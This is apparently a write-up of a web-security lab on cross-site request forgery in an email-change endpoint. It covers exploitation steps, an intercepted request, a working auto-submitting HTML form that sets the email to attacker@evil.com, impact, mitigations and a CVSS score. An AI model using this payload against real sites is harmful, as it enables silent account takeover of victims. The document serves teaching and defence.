# Title: Cross-Site Request Forgery (CSRF) in Email Change Function (No Defenses)

## Description
The application is vulnerable to Cross-Site Request Forgery in the "change email address" functionality. The request that updates a user's email relies solely on the session cookie for authorization and contains no anti-CSRF token or other unpredictable parameter. Because the cookie is sent automatically by the browser on cross-site requests, an attacker can host a malicious page that silently submits the email-change request on behalf of a logged-in victim.

## Steps to Exploit
1. Log in and change the email address while intercepting the `POST /my-account/change-email` request.
2. Note that the request has no CSRF token — only the session cookie and the `email` parameter.
3. Build an HTML page containing an auto-submitting form targeting the endpoint.
4. Host the page on the exploit server and deliver it to a logged-in victim.
5. When the victim loads the page, their email is changed without consent.

## Proof of Concept

**Vulnerable request:**
```
POST /my-account/change-email HTTP/1.1
Host: LAB-ID.web-security-academy.net
Cookie: session=VICTIM-SESSION
Content-Type: application/x-www-form-urlencoded

email=victim@normal.com
```

**Malicious exploit (hosted on attacker site):**
```html
<html>
  <body>
    <form action="https://<LAB-ID = 0a4d00e9045ad9bd80430319005800f0>.web-security-academy.net/my-account/change-email" method="POST">
      <input type="hidden" name="email" value="attacker@evil.com">
    </form>
    <script>document.forms[0].submit();</script>
  </body>
</html>
```

When a logged-in victim opens this page, the form auto-submits using the victim's cookies, changing the account email to `attacker@evil.com`.

![6101](images/6101.png)
![6102](images/6102.png)
![6103](images/6103.png)
![6104](images/6104.png)

## Impact
- Attacker can change the victim's email address, enabling a subsequent password reset and full account takeover.
- Any state-changing action lacking CSRF protection can be forced on victims.
- Loss of account integrity and confidentiality.
- No victim awareness — the attack is silent.

## Mitigation / Remediation
1. Implement anti-CSRF tokens (synchronizer token pattern) on all state-changing requests and validate them server-side.
2. Set session cookies to `SameSite=Lax` or `Strict`.
3. Require re-authentication or current-password confirmation for sensitive changes (e.g., email update).
4. Validate the `Origin`/`Referer` header as defense-in-depth.

## CVSS Score
**CVSS v3.1 Score: 6.5 (Medium)**
**Vector:** `CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:N/I:H/A:N`

### CVSS Justification
- **Attack Vector: Network** — Delivered via a malicious web page.
- **Attack Complexity: Low** — A standard auto-submitting form suffices.
- **Privileges Required: None** — Attacker needs no account on the target.
- **User Interaction: Required** — Victim must visit the malicious page while authenticated.
- **Scope: Unchanged** — Impact remains within the application.
- **Confidentiality Impact: None** — No direct data disclosure by the request itself.
- **Integrity Impact: High** — Critical account attribute (email) is changed, enabling takeover.
- **Availability Impact: None** — No service disruption.
